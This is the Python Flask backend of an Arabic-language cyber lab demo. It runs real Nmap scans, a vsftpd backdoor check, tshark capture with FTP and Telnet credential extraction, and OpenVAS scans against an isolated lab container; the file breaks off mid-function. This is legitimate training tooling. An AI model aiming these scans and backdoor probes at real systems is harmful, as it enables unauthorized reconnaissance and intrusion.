#!/usr/bin/env python3
"""CyberLab Live — interactive demo platform for the Case 1 lab.

Runs REAL tools (Nmap, tshark/Wireshark, OpenVAS/GVM via GMP, Metasploit)
inside the isolated 172.28.0.0/24 lab and streams their live output to a
local web UI.  Nothing here is simulated: every number, packet, session and
scan result comes from the running tools on this machine.

The server is meant to be launched as root (see start_live_demo.sh) because
Nmap SYN scans, tshark capture and systemctl need privileges.  Metasploit is
started as the regular "kali" user (uid 1000) so it behaves exactly like the
original evidence session.
"""
from __future__ import annotations

import csv
import datetime as _dt
import fcntl
import ftplib
import json
import os
import pathlib
import pty
import re
import select
import shlex
import shutil
import signal
import socket
import struct
import subprocess
import sys
import termios
import threading
import time
import urllib.request
import uuid
import xml.etree.ElementTree as ET
from typing import Any, Optional

from flask import Flask, abort, jsonify, render_template, request, send_from_directory, Response

# --------------------------------------------------------------------------
# Paths / constants
# --------------------------------------------------------------------------
PLAT_DIR = pathlib.Path(__file__).resolve().parent
ROOT = PLAT_DIR.parent
RUNS = PLAT_DIR / "runs"
for _sub in ("nmap", "pcap", "msf"):
    (RUNS / _sub).mkdir(parents=True, exist_ok=True)

TARGET = "172.28.0.10"
ATTACKER = "172.28.0.1"
LAB_NET = "172.28.0.0/24"
CONTAINER = "ms2"
CASE_LINE = "Case 1 — Legacy File Server · FTP · SMB/Samba · Telnet"

GVM_USER = os.environ.get("GVM_USER", "admin")
GVM_PASS = os.environ.get("GVM_PASS", "")
GVM_SOCK = "/run/gvmd/gvmd.sock"
RUNUSER = "/usr/sbin/runuser" if os.path.exists("/usr/sbin/runuser") else "runuser"
GVM_SERVICES = ["redis-server", "ospd-openvas", "notus-scanner", "gvmd", "gsad"]
GVM_TASK_PRIMARY_NAME = "CyberLab - Full and Fast"
GVM_DEMO_NAME = "CyberLab Live Scan"
GVM_TARGET_ID = "6ef97f12-fd62-4681-baac-8137a5bbb7f5"
GVM_CONFIG_ID = "daba56c8-73ec-11df-a475-002264764cea"
GVM_SCANNER_ID = "08b69003-5fc2-4037-a479-93b440211c73"

KALI_UID = 1000
KALI_GID = 1000

app = Flask(__name__, static_folder=str(PLAT_DIR / "static"), template_folder=str(PLAT_DIR / "templates"))
app.json.ensure_ascii = False
if __package__:
    from .briefing import api as report_api
else:
    from briefing import api as report_api
app.register_blueprint(report_api)
app.config["SEND_FILE_MAX_AGE_DEFAULT"] = 0

import logging
logging.getLogger("werkzeug").setLevel(logging.WARNING)


# --------------------------------------------------------------------------
# Small helpers
# --------------------------------------------------------------------------
def now_iso() -> str:
    return _dt.datetime.now().strftime("%Y-%m-%d %H:%M:%S")


def run_cmd(args, timeout=30, **kw):
    """subprocess.run wrapper that never raises on non-zero exit."""
    try:
        return subprocess.run(args, stdout=subprocess.PIPE, stderr=subprocess.PIPE,
                              text=True, timeout=timeout, **kw)
    except subprocess.TimeoutExpired as e:
        class _R:
            returncode = 124
            stdout = (e.stdout or "") if isinstance(e.stdout, str) else ""
            stderr = (e.stderr or "") if isinstance(e.stderr, str) else ""
        return _R()
    except Exception as e:  # noqa: BLE001
        class _R:
            returncode = 127
            stdout = ""
            stderr = str(e)
        return _R()


def tcp_open(host: str, port: int, timeout: float = 0.25) -> bool:
    try:
        with socket.create_connection((host, port), timeout=timeout):
            return True
    except OSError:
        return False


def bridge_iface() -> Optional[str]:
    p = run_cmd(["ip", "-o", "-4", "addr", "show"], timeout=5)
    for line in p.stdout.splitlines():
        if f"{ATTACKER}/" in line:
            parts = line.split()
            if len(parts) >= 2:
                return parts[1].split("@")[0]
    return None


def cpu_snapshot():  # tiny helper kept for extension points
    return {"ts": time.time()}


# --------------------------------------------------------------------------
# Lab / Docker / GVM service management
# --------------------------------------------------------------------------
_lab_lock = threading.Lock()
_gvm_ensure_lock = threading.Lock()


def ms2_running() -> bool:
    p = run_cmd(["docker", "inspect", "-f", "{{.State.Running}}", CONTAINER], timeout=8)
    return p.stdout.strip() == "true"


def ensure_ms2() -> bool:
    with _lab_lock:
        if ms2_running() and tcp_open(TARGET, 21, 0.4):
            return True
        run_cmd(["docker", "start", CONTAINER], timeout=40)
        for _ in range(40):
            if tcp_open(TARGET, 21, 0.4) or tcp_open(TARGET, 22, 0.4):
                return True
            time.sleep(0.5)
        return False


def svc_active(name: str) -> bool:
    p = run_cmd(["systemctl", "is-active", name], timeout=6)
    return p.stdout.strip() == "active"


def ensure_gvm() -> bool:
    with _gvm_ensure_lock:
        if not svc_active("postgresql"):
            run_cmd(["systemctl", "start", "postgresql"], timeout=40)
            time.sleep(1)
        for svc in GVM_SERVICES:
            if not svc_active(svc):
                run_cmd(["systemctl", "start", svc], timeout=45)
                if svc == "gvmd":
                    for _ in range(40):
                        if os.path.exists(GVM_SOCK):
                            break
                        time.sleep(0.5)
                else:
                    time.sleep(1.0)
        for _ in range(50):
            if os.path.exists(GVM_SOCK) and svc_active("gvmd"):
                break
            time.sleep(0.4)
        return svc_active("gvmd")


def gmp(xml: str, timeout: int = 25):
    cmd = [RUNUSER, "-u", "_gvm", "--", "gvm-cli",
           "--gmp-username", GVM_USER, "--gmp-password", GVM_PASS,
           "socket", "--socketpath", GVM_SOCK, "-X", xml]
    p = run_cmd(cmd, timeout=timeout)
    return p.stdout or "", p.stderr or ""


# --------------------------------------------------------------------------
# GVM / OpenVAS parsing
# --------------------------------------------------------------------------
def _txt(el, path: str, default: str = "") -> str:
    if el is None:
        return default
    x = el.find(path)
    return (x.text or "").strip() if x is not None and x.text else default


def _parse_iso(s: str):
    try:
        return _dt.datetime.strptime(s, "%Y-%m-%dT%H:%M:%SZ")
    except Exception:
        return None


def _fmt_duration(a: str, b: str) -> str:
    da, db = _parse_iso(a), _parse_iso(b)
    if not da or not db:
        return ""
    secs = max(0, int((db - da).total_seconds()))
    if secs >= 3600:
        return f"{secs // 3600} س {secs % 3600 // 60} د"
    if secs >= 60:
        return f"{secs // 60} د {secs % 60} ث"
    return f"{secs} ث"


def parse_tasks(xml_text: str) -> list[dict]:
    root = ET.fromstring(xml_text)
    out = []
    for t in root.findall(".//task"):
        tid = t.get("id", "")
        if not tid:
            continue
        last = t.find("last_report/report")
        lr: dict[str, Any] = {}
        if last is not None:
            counts = {"critical": 0, "high": 0, "medium": 0, "low": 0, "log": 0}
            rc = last.find("result_count")
            if rc is not None:
                for k in counts:
                    v = rc.findtext(k)
                    if v and v.strip().isdigit():
                        counts[k] = int(v.strip())
            sev_txt = _txt(last, "severity", "0")
            try:
                sev = float(sev_txt)
            except ValueError:
                sev = 0.0
            lr = {
                "id": last.get("id", ""),
                "timestamp": _txt(last, "timestamp"),
                "scan_start": _txt(last, "scan_start"),
                "scan_end": _txt(last, "scan_end"),
                "counts": counts,
                "total": sum(counts.values()),
                "severity": sev,
                "duration": _fmt_duration(_txt(last, "scan_start"), _txt(last, "scan_end")),
            }
        progress_txt = _txt(t, "progress", "-1")
        try:
            progress = int(float(progress_txt))
        except ValueError:
            progress = -1
        rc_el = t.find("report_count")
        report_count = 0
        if rc_el is not None and rc_el.text and rc_el.text.strip().isdigit():
            report_count = int(rc_el.text.strip())
        out.append({
            "id": tid,
            "name": _txt(t, "name"),
            "comment": _txt(t, "comment"),
            "status": _txt(t, "status"),
            "progress": progress,
            "report_count": report_count,
            "created": _txt(t, "creation_time"),
            "last_report": lr,
        })
    return out


_tasks_cache_lock = threading.Lock()
_tasks_cache: dict[str, Any] = {"t": 0.0, "tasks": [], "error": None}


def fetch_tasks(force: bool = False):
    with _tasks_cache_lock:
        if not force and _tasks_cache["tasks"] and time.time() - _tasks_cache["t"] < 3.0:
            return _tasks_cache["tasks"], _tasks_cache["error"]
        if not os.path.exists(GVM_SOCK):
            _tasks_cache["error"] = "gvmd غير جاهز (لا يوجد socket)"
            _tasks_cache["t"] = time.time()
            return _tasks_cache["tasks"], _tasks_cache["error"]
        try:
            out, err = gmp("<get_tasks/>", timeout=12)
            if "<get_tasks_response" not in out:
                raise RuntimeError((err or out or "استجابة GMP فارغة")[:200])
            tasks = parse_tasks(out)
            _tasks_cache.update(t=time.time(), tasks=tasks, error=None)
        except Exception as e:  # noqa: BLE001
            _tasks_cache["error"] = str(e)
            _tasks_cache["t"] = time.time()
        return _tasks_cache["tasks"], _tasks_cache["error"]


def pick_primary(tasks: list[dict]) -> Optional[dict]:
    for t in tasks:
        if t["name"] == GVM_TASK_PRIMARY_NAME:
            return t
    with_rep = [t for t in tasks if t.get("last_report")]
    return with_rep[0] if with_rep else (tasks[0] if tasks else None)


def pick_demo(tasks: list[dict]) -> Optional[dict]:
    demos = [t for t in tasks if t["name"] == GVM_DEMO_NAME]
    demos.sort(key=lambda t: t.get("created", ""))
    return demos[-1] if demos else None


_report_cache_lock = threading.Lock()
_report_cache: dict[str, Any] = {}  # report_id -> {"t":..., "data":...}


def parse_report_results(xml_text: str) -> dict:
    root = ET.fromstring(xml_text)
    reports = root.findall(".//report")
    if not reports:
        raise RuntimeError("لا يوجد تقرير في استجابة GMP")
    report = next((r for r in reports if r.find("results") is not None), reports[-1])

    counts = {"critical": 0, "high": 0, "medium": 0, "low": 0, "log": 0}
    rc = report.find("result_count")
    if rc is not None:
        for k in counts:
            v = rc.findtext(k)
            if v and v.strip().isdigit():
                counts[k] = int(v.strip())

    results = []
    seen = set()
    raw_counts = {"critical": 0, "high": 0, "medium": 0, "low": 0, "log": 0}
    for r in report.findall(".//results/result"):
        name = _txt(r, "name") or _txt(r, "nvt/name")
        if not name:
            continue
        nvt = r.find("nvt")
        cves = []
        if nvt is not None:
            for ref in nvt.findall("refs/ref"):
                if ref.get("type", "").lower() == "cve" and ref.get("id"):
                    cves.append(ref.get("id"))
        port = _txt(r, "port")
        if port and "/" not in port:
            port = port + "/tcp"
        host = _txt(r, "host")
        threat = _txt(r, "threat").lower()
        sev_txt = _txt(r, "severity", "0")
        try:
            cvss = float(sev_txt)
        except ValueError:
            cvss = 0.0
        if threat in counts:
            sev = threat
        elif threat == "log":
            sev = "log"
        elif cvss >= 9:
            sev = "critical"
        elif cvss >= 7:
            sev = "high"
        elif cvss >= 4:
            sev = "medium"
        elif cvss > 0:
            sev = "low"
        else:
            sev = "log"
        raw_counts[sev] += 1
        family = _txt(nvt, "family") if nvt is not None else ""
        summary = re.sub(r"\s+", " ", _txt(r, "description") or _txt(nvt, "summary"))[:260]
        key = (name, tuple(cves), port, host, round(cvss, 1))
        if key in seen:
            continue
        seen.add(key)
        results.append({
            "name": name, "cve": ", ".join(cves[:2]), "cvss": round(cvss, 1),
            "severity": sev, "port": port, "host": host, "family": family, "summary": summary,
        })
    if not any(counts.values()):
        counts = raw_counts
    results.sort(key=lambda x: (-x["cvss"], x["name"]))
    return {
        "counts": counts,
        "total": sum(counts.values()),
        "results": results[:250],
        "unique": len(results),
        "scan_start": _txt(report, "scan_start"),
        "scan_end": _txt(report, "scan_end"),
    }


def fetch_report_results(report_id: str, force: bool = False) -> dict:
    with _report_cache_lock:
        cached = _report_cache.get(report_id)
        if cached and not force and time.time() - cached["t"] < 180:
            return cached["data"]
    out, err = gmp(f'<get_reports report_id="{report_id}" details="1" ignore_pagination="1"/>', timeout=60)
    if "<get_reports_response" not in out:
        raise RuntimeError((err or out or "فشل جلب التقرير")[:200])
    data = parse_report_results(out)
    with _report_cache_lock:
        _report_cache[report_id] = {"t": time.time(), "data": data}
    return data


# --------------------------------------------------------------------------
# Nmap runner
# --------------------------------------------------------------------------
NMAP_PRESETS: dict[str, dict] = {
    "discover": {
        "title": "اكتشاف الأجهزة على الشبكة",
        "desc": "ARP/Ping sweep لكل عناوين labnet لاكتشاف المضيفين النشطين.",
        "eta": "4 ث",
        "args": ["-sn", "172.28.0.0/24"],
    },
    "quick": {
        "title": "فحص سريع (أعلى 50 منفذًا)",
        "desc": "مسح SYN مع كشف الخدمات والإصدارات لأشهر 50 منفذًا.",
        "eta": "10–25 ث",
        "args": ["-sS", "-sV", "--top-ports", "50", "-T4", "172.28.0.10"],
    },
    "case1": {
        "title": "خدمات Case 1 بالتفصيل",
        "desc": "FTP · SSH · Telnet · SMTP · HTTP · SMB/Samba مع السكربتات الافتراضية.",
        "eta": "20–40 ث",
        "args": ["-sS", "-sV", "-sC", "-p", "21,22,23,25,80,139,445", "172.28.0.10"],
    },
    "vsftpd": {
        "title": "إثبات الباب الخلفي vsftpd",
        "desc": "سكربت NSE يؤكد CVE-2011-2523 ويعيد uid=0(root).",
        "eta": "2 ث",
        "args": ["-p", "21", "--script", "ftp-vsftpd-backdoor", "172.28.0.10"],
    },
    "samba": {
        "title": "بصمة Samba (SMB)",
        "desc": "كشف نظام التشغيل والإصدار Samba 3.0.20 على 139/445.",
        "eta": "3 ث",
        "args": ["-p", "139,445", "--script", "smb-os-discovery", "172.28.0.10"],
    },
    "full": {
        "title": "المسح الكامل (65,535 منفذًا)",
        "desc": "نفس أمر المشروع: -sS -sV -sC -O -p- مع تحديثات تقدّم كل 5 ث.",
        "eta": "96 ث",
        "args": ["-sS", "-sV", "-sC", "-O", "-p-", "-T4", "--version-light", "--stats-every", "5s", "172.28.0.10"],
    },
}

NMAP_PORT_RE = re.compile(r"^(\d+)/(tcp|udp)\s+(open(?:\|filtered)?)\s+(\S+)(?:\s+(.*))?$")
NMAP_HOST_RE = re.compile(r"^Nmap scan report for (.+)$")


class NmapRun:
    def __init__(self, cmd: list[str], preset: str):
        self.id = uuid.uuid4().hex[:10]
        self.cmd = cmd
        self.preset = preset
        self.lines: list[str] = []
        self.lock = threading.Lock()
        self.done = False
        self.meta: dict[str, Any] = {}
        self.proc: Optional[subprocess.Popen] = None
        self.started = time.time()
        stamp = time.strftime("%Y%m%d_%H%M%S")
        self.file = RUNS / "nmap" / f"nmap_live_{stamp}_{self.id[:4]}.txt"

    def start(self):
        self.proc = subprocess.Popen(self.cmd, stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                                     stdin=subprocess.DEVNULL, text=True, bufsize=1, cwd=str(ROOT))
        threading.Thread(target=self._reader, daemon=True).start()

    def _reader(self):
        hosts: list[dict] = []
        ports: dict[tuple, dict] = {}
        cmdline = "$ " + " ".join(self.cmd)
        with open(self.file, "w", encoding="utf-8") as f:
            f.write(cmdline + "\n" + "=" * 72 + "\n\n")
            f.flush()
            assert self.proc and self.proc.stdout is not None
            for raw in self.proc.stdout:
                line = raw.rstrip("\n")
                with self.lock:
                    self.lines.append(line)
                f.write(line + "\n")
                f.flush()
                m = NMAP_HOST_RE.match(line.strip())
                if m:
                    label = m.group(1).strip()
                    ipm = re.search(r"\((\d+\.\d+\.\d+\.\d+)\)", label)
                    ip = ipm.group(1) if ipm else label
                    host_name = label.split(" (")[0] if ipm else ""
                    if not any(h["ip"] == ip for h in hosts):
                        hosts.append({"ip": ip, "name": host_name if host_name != ip else ""})
                pm = NMAP_PORT_RE.match(line.strip())
                if pm:
                    port, proto, state, service, ver = pm.groups()
                    key = (int(port), proto)
                    ports[key] = {
                        "port": int(port), "proto": proto, "state": state,
                        "service": service, "version": (ver or "").strip(),
                    }
        rc = self.proc.wait() if self.proc else -1
        meta = {
            "run_id": self.id,
            "cmd": " ".join(self.cmd),
            "returncode": rc,
            "duration": round(time.time() - self.started, 1),
            "file": str(self.file.relative_to(ROOT)),
            "hosts": hosts,
            "ports": sorted(ports.values(), key=lambda p: (p["port"], p["proto"])),
            "stopped": rc not in (0, 1),
        }
        with self.lock:
            self.meta = meta
            self.done = True


NMAP_LOCK = threading.Lock()
NMAP_RUNS: dict[str, NmapRun] = {}
NMAP_ACTIVE: Optional[NmapRun] = None


def validate_nmap_args(args_str: str) -> tuple[Optional[list[str]], Optional[str]]:
    args_str = (args_str or "").strip()
    if not args_str:
        return None, "أدخل خيارات Nmap أولًا"
    if len(args_str) > 400:
        return None, "الأمر طويل جدًا"
    if re.search(r"[;&|`$<>\n\r\"'\\]", args_str):
        return None, "رموز غير مسموحة في الأمر — استخدم خيارات Nmap فقط"
    try:
        tokens = shlex.split(args_str)
    except ValueError:
        return None, "صيغة الخيارات غير صحيحة"
    allowed = {TARGET, LAB_NET}
    for tok in tokens:
        if tok.startswith("-o") or tok in ("--resume", "--append-output"):
            return None, "خيارات كتابة الملفات (-o) غير مسموحة هنا؛ الخادم يحفظ المخرجات تلقائيًا"
    for ip in re.findall(r"\b(?:\d{1,3}\.){3}\d{1,3}(?:/\d{1,2})?\b", args_str):
        if ip not in allowed:
            return None, f"العنوان {ip} خارج النطاق المصرّح به ({LAB_NET}) — الحارس الأمني رفض الأمر"
    has_target = any(re.fullmatch(r"(?:\d{1,3}\.){3}\d{1,3}(?:/\d{1,2})?", tok) for tok in tokens)
    if not has_target:
        tokens.append(TARGET)
    return tokens, None


@app.get("/api/nmap/presets")
def api_nmap_presets():
    return jsonify({
        "presets": [{
            "id": k, "title": v["title"], "desc": v["desc"], "eta": v["eta"],
            "cmd": "nmap " + " ".join(v["args"]),
        } for k, v in NMAP_PRESETS.items()],
        "target": TARGET,
    })


@app.post("/api/nmap/run")
def api_nmap_run():
    global NMAP_ACTIVE
    data = request.get_json(silent=True) or {}
    preset = data.get("preset")
    custom = data.get("args")
    if preset and preset in NMAP_PRESETS:
        cmd = ["nmap"] + list(NMAP_PRESETS[preset]["args"])
        label = preset
    else:
        tokens, err = validate_nmap_args(custom or "")
        if err:
            return jsonify(ok=False, error=err), 400
        cmd = ["nmap"] + tokens  # type: ignore[list-item]
        label = "custom"
    with NMAP_LOCK:
        if NMAP_ACTIVE and not NMAP_ACTIVE.done:
            return jsonify(ok=False, error="هناك فحص Nmap قيد التنفيذ بالفعل"), 409
        ensure_ms2()
        run = NmapRun(cmd, label)
        NMAP_RUNS[run.id] = run
        NMAP_ACTIVE = run
        run.start()
    # keep history bounded
    if len(NMAP_RUNS) > 12:
        for rid in list(NMAP_RUNS.keys())[:-12]:
            if rid != (NMAP_ACTIVE.id if NMAP_ACTIVE else ""):
                NMAP_RUNS.pop(rid, None)
    return jsonify(ok=True, run_id=run.id, cmd=" ".join(cmd), preset=label)


@app.get("/api/nmap/stream/<run_id>")
def api_nmap_stream(run_id: str):
    run = NMAP_RUNS.get(run_id)
    if not run:
        abort(404)

    def gen():
        idx = 0
        while True:
            with run.lock:
                new = run.lines[idx:]
                idx = len(run.lines)
                done = run.done
                meta = run.meta
            for line in new:
                yield f"event: line\ndata: {json.dumps(line)}\n\n"
            if done:
                yield f"event: done\ndata: {json.dumps(meta)}\n\n"
                break
            time.sleep(0.12)

    return Response(gen(), mimetype="text/event-stream",
                    headers={"Cache-Control": "no-cache", "X-Accel-Buffering": "no"})


@app.post("/api/nmap/stop")
def api_nmap_stop():
    with NMAP_LOCK:
        run = NMAP_ACTIVE
    if run and not run.done and run.proc and run.proc.poll() is None:
        try:
            run.proc.terminate()
        except Exception:
            pass
        return jsonify(ok=True, message="تم إرسال طلب إيقاف الفحص")
    return jsonify(ok=True, message="لا يوجد فحص قيد التنفيذ")


@app.get("/api/nmap/history")
def api_nmap_history():
    files = sorted((RUNS / "nmap").glob("*.txt"), key=lambda p: p.stat().st_mtime, reverse=True)[:8]
    active = None
    with NMAP_LOCK:
        if NMAP_ACTIVE and not NMAP_ACTIVE.done:
            active = {"run_id": NMAP_ACTIVE.id, "cmd": " ".join(NMAP_ACTIVE.cmd)}
    return jsonify({
        "active": active,
        "runs": [{
            "name": f.name, "size": f.stat().st_size,
            "mtime": _dt.datetime.fromtimestamp(f.stat().st_mtime).strftime("%H:%M:%S"),
            "url": f"/api/nmap/file/{f.name}",
        } for f in files],
    })


@app.get("/api/nmap/file/<path:name>")
def api_nmap_file(name: str):
    return send_from_directory(RUNS / "nmap", name, as_attachment=False)


# --------------------------------------------------------------------------
# Live packet capture (tshark) + analysis
# --------------------------------------------------------------------------
class CaptureState:
    def __init__(self):
        self.lock = threading.RLock()
        self.running = False
        self.iface: Optional[str] = None
        self.pcap: Optional[pathlib.Path] = None
        self.pcap_tmp: Optional[pathlib.Path] = None
        self.live_proc: Optional[subprocess.Popen] = None
        self.save_proc: Optional[subprocess.Popen] = None
        self.reader: Optional[threading.Thread] = None
        self.rows: list[dict] = []
        self.started: Optional[float] = None
        self.analysis: Optional[dict] = None
        self.error: Optional[str] = None
        self._live_fh = None
        self._save_fh = None

    def reset_locked(self):
        self.rows = []
        self.started = None
        self.analysis = None
        self.error = None


CAP = CaptureState()


def _parse_live_line(line: str) -> Optional[dict]:
    line = line.rstrip("\n")
    if not line:
        return None
    try:
        parts = next(csv.reader([line], delimiter="~", quotechar='"'))
    except Exception:
        parts = line.split("~")
    parts = [p.strip('"') for p in parts]
    if len(parts) < 7:
        return None
    info = "~".join(parts[6:])
    try:
        length = int(float(parts[5] or 0))
    except ValueError:
        length = 0
    return {
        "no": parts[0], "time": parts[1], "src": parts[2], "dst": parts[3],
        "proto": parts[4], "len": length, "info": info,
    }


def _capture_reader(proc: subprocess.Popen):
    assert proc.stdout is not None
    for raw in proc.stdout:
        row = _parse_live_line(raw)
        if not row:
            continue
        with CAP.lock:
            if CAP.live_proc is proc:
                CAP.rows.append(row)
                if len(CAP.rows) > 20000:
                    CAP.rows = CAP.rows[-15000:]


def start_capture() -> tuple[bool, str]:
    with CAP.lock:
        if CAP.running:
            return False, "الالتقاط يعمل بالفعل"
        ensure_ms2()
        iface = bridge_iface()
        if not iface:
            return False, "لم يتم العثور على واجهة جسر المعمل (172.28.0.1)"
        stamp = time.strftime("%Y%m%d_%H%M%S")
        pcap = RUNS / "pcap" / f"live_{stamp}.pcap"
        # tshark drops root privileges after opening the capture device, so it
        # cannot traverse /home/kali (mode 700).  Record into world-traversable
        # /tmp and move the finished file into the project on stop.
        tmp_pcap = pathlib.Path("/tmp") / f"cyberlab_live_{stamp}.pcap"
        try:
            tmp_pcap.unlink()
        except FileNotFoundError:
            pass
        log_save = RUNS / "pcap" / f"live_{stamp}.save.log"
        log_live = RUNS / "pcap" / f"live_{stamp}.live.log"
        self_fh_save = open(log_save, "w", encoding="utf-8")
        self_fh_live = open(log_live, "w", encoding="utf-8")
        save_proc = subprocess.Popen(
            ["tshark", "-i", iface, "-w", str(tmp_pcap), "-q"],
            stdout=subprocess.DEVNULL, stderr=self_fh_save, stdin=subprocess.DEVNULL,
        )
        time.sleep(0.6)
        if save_proc.poll() is not None:
            self_fh_save.close()
            self_fh_live.close()
            try:
                err_tail = log_save.read_text(encoding="utf-8", errors="replace").strip()[-200:]
            except Exception:
                err_tail = ""
            return False, "فشل بدء حفظ الحزم (tshark) — تحقق من الصلاحيات" + (f": {err_tail}" if err_tail else "")
        live_proc = subprocess.Popen(
            ["tshark", "-i", iface, "-l", "-T", "fields",
             "-E", "separator=~", "-E", "quote=d",
             "-e", "frame.number", "-e", "frame.time_relative",
             "-e", "ip.src", "-e", "ip.dst",
             "-e", "_ws.col.Protocol", "-e", "frame.len", "-e", "_ws.col.Info"],
            stdout=subprocess.PIPE, stderr=self_fh_live, stdin=subprocess.DEVNULL,
            text=True, bufsize=1,
        )
        CAP.reset_locked()
        CAP.running = True
        CAP.iface = iface
        CAP.pcap = pcap
        CAP.pcap_tmp = tmp_pcap
        CAP.live_proc = live_proc
        CAP.save_proc = save_proc
        CAP.started = time.time()
        CAP._live_fh = self_fh_live
        CAP._save_fh = self_fh_save
        CAP.reader = threading.Thread(target=_capture_reader, args=(live_proc,), daemon=True)
        CAP.reader.start()
        return True, f"بدأ الالتقاط على {iface}"


def _tshark_fields(pcap: pathlib.Path, display_filter: Optional[str], fields: list[str],
                   separator: str = "|") -> tuple[list[list[str]], str]:
    cmd = ["tshark", "-r", str(pcap)]
    if display_filter:
        cmd += ["-Y", display_filter]
    cmd += ["-T", "fields", "-E", f"separator={separator}", "-E", "quote=d"]
    for f in fields:
        cmd += ["-e", f]
    p = run_cmd(cmd, timeout=20)
    if p.returncode != 0 and not p.stdout:
        return [], (p.stderr or "فشل tshark").strip()[:300]
    rows = []
    for line in p.stdout.splitlines():
        if not line.strip():
            continue
        try:
            vals = next(csv.reader([line], delimiter=separator, quotechar='"'))
        except Exception:
            vals = line.split(separator)
        vals = [v.strip('"') for v in vals]
        rows.append(vals)
    return rows, ""


def _decode_telnet_hex(hexstr: str) -> str:
    try:
        data = bytes.fromhex(hexstr.replace(":", "").replace(" ", ""))
    except Exception:
        return ""
    chars = []
    for b in data:
        if 32 <= b < 127 or b in (10, 13):
            chars.append(chr(b))
    return "".join(chars).replace("\r", "").strip()


def analyze_pcap(pcap: pathlib.Path) -> dict:
    res: dict[str, Any] = {
        "pcap": str(pcap.relative_to(ROOT)) if str(pcap).startswith(str(ROOT)) else str(pcap),
        "file": pcap.name, "url": f"/api/pcap/{pcap.name}",
        "size": pcap.stat().st_size if pcap.exists() else 0,
        "packets": 0, "duration": "—", "protocols": [], "conv": "",
        "ftp": [], "telnet": [], "http": [], "streams": [],
    }
    if not pcap.exists() or pcap.stat().st_size == 0:
        res["error"] = "ملف الالتقاط فارغ"
        return res
    p = run_cmd(["capinfos", "-c", "-s", "-u", str(pcap)], timeout=15)
    out = p.stdout or ""
    m = re.search(r"Number of packets:\s*(\d+)", out)
    if m:
        res["packets"] = int(m.group(1))
    m = re.search(r"Capture duration:\s*([\d.]+)\s*seconds", out)
    if m:
        res["duration"] = f"{float(m.group(1)):.1f} ث"
    m = re.search(r"File size:\s*(\d+)\s*bytes", out)
    if m:
        res["size"] = int(m.group(1))

    # protocol hierarchy
    ph = run_cmd(["tshark", "-r", str(pcap), "-q", "-z", "io,phs"], timeout=20)
    protos = []
    for line in (ph.stdout or "").splitlines():
        mm = re.match(r"^\s*(\S[^\s]*)\s+frames:(\d+)\s+bytes:(\d+)", line)
        if mm:
            name, frames, bts = mm.group(1), int(mm.group(2)), int(mm.group(3))
            if frames > 0 and name not in ("frame", "eth"):
                protos.append({"name": name, "frames": frames, "bytes": bts})
    protos.sort(key=lambda x: (-x["frames"], x["name"]))
    res["protocols"] = protos[:10]
    if protos and not res["packets"]:
        res["packets"] = max(x["frames"] for x in protos)

    # conversations
    cv = run_cmd(["tshark", "-r", str(pcap), "-q", "-z", "conv,tcp"], timeout=20)
    conv_txt = cv.stdout or ""
    # trim the banner / header noise but keep table
    lines = [l for l in conv_txt.splitlines() if l.strip()]
    res["conv"] = "\n".join(lines[:40])

    # FTP commands
    rows, _ = _tshark_fields(pcap, "ftp.request.command",
                             ["frame.number", "ip.src", "ip.dst", "ftp.request.command", "ftp.request.arg"])
    for r in rows:
        if len(r) < 5:
            continue
        res["ftp"].append({"frame": r[0], "src": r[1], "dst": r[2], "cmd": r[3], "arg": r[4]})

    # Telnet payloads (hex -> printable)
    rows, _ = _tshark_fields(pcap, "telnet",
                             ["frame.number", "ip.src", "ip.dst", "tcp.payload"])
    for r in rows:
        if len(r) < 4:
            continue
        txt = _decode_telnet_hex(r[3])
        if txt:
            res["telnet"].append({"frame": r[0], "src": r[1], "dst": r[2], "text": txt})

    # HTTP requests
    rows, _ = _tshark_fields(pcap, "http.request",
                             ["frame.number", "http.request.method", "http.host", "http.request.uri", "http.user_agent"])
    for r in rows:
        if len(r) < 5:
            continue
        res["http"].append({"frame": r[0], "method": r[1], "host": r[2], "uri": r[3], "ua": r[4]})

    # TCP stream numbers
    rows, _ = _tshark_fields(pcap, "tcp", ["tcp.stream"])
    streams = sorted({int(r[0]) for r in rows if r and r[0].isdigit()})
    res["streams"] = streams
    return res


def stop_capture(analyze: bool = True) -> dict:
    with CAP.lock:
        if not CAP.running and CAP.analysis is not None:
            return CAP.analysis
        live, save, pcap, iface = CAP.live_proc, CAP.save_proc, CAP.pcap, CAP.iface
        tmp_pcap = CAP.pcap_tmp
        CAP.running = False
        reader = CAP.reader
    if live and live.poll() is None:
        live.terminate()
        try:
            live.wait(timeout=2)
        except Exception:
            live.kill()
    if save and save.poll() is None:
        try:
            save.send_signal(signal.SIGINT)
            save.wait(timeout=5)
        except Exception:
            save.terminate()
            try:
                save.wait(timeout=2)
            except Exception:
                save.kill()
    if reader:
        reader.join(timeout=2)
    with CAP.lock:
        for fh in (CAP._live_fh, CAP._save_fh):
            try:
                if fh:
                    fh.close()
            except Exception:
                pass
        CAP._live_fh = None
        CAP._save_fh = None
        CAP.live_proc = None
        CAP.save_proc = None
        CAP.pcap_tmp = None
        entire_rows = list(CAP.rows)
        ended = time.time()
    if analyze and tmp_pcap and pcap:
        if tmp_pcap.exists() and tmp_pcap.stat().st_size > 0:
            try:
                pcap.parent.mkdir(parents=True, exist_ok=True)
                shutil.move(str(tmp_pcap), str(pcap))
                try:
                    os.chown(pcap, KALI_UID, KALI_GID)
                except Exception:
                    pass
                os.chmod(pcap, 0o644)
            except Exception as e:  # noqa: BLE001
                with CAP.lock:
                    CAP.error = f"تعذر نقل ملف الالتقاط: {e}"
        try:
            if tmp_pcap.exists():
                tmp_pcap.unlink()
        except Exception:
            pass
    if analyze and pcap and pcap.exists():
        analysis = analyze_pcap(pcap)
        analysis["iface"] = iface
        analysis["live_rows"] = len(entire_rows)
        analysis["stopped_at"] = now_iso()
        with CAP.lock:
            CAP.analysis = analysis
        return analysis
    return {"error": "لا يوجد التقاط محفوظ"}


@app.post("/api/capture/start")
def api_capture_start():
    ok, msg = start_capture()
    if not ok:
        return jsonify(ok=False, error=msg), 400
    with CAP.lock:
        return jsonify(ok=True, message=msg, iface=CAP.iface, pcap=CAP.pcap.name if CAP.pcap else None)


@app.post("/api/capture/stop")
def api_capture_stop():
    try:
        analysis = stop_capture(analyze=True)
        analysis["ok"] = True
        return jsonify(analysis)
    except Exception as e:  # noqa: BLE001
        return jsonify(ok=False, error=str(e)), 500


@app.get("/api/capture/state")
def api_capture_state():
    since = request.args.get("since", "0")
    try:
        since_i = max(0, int(since))
    except ValueError:
        since_i = 0
    with CAP.lock:
        rows = CAP.rows[since_i:]
        total = len(CAP.rows)
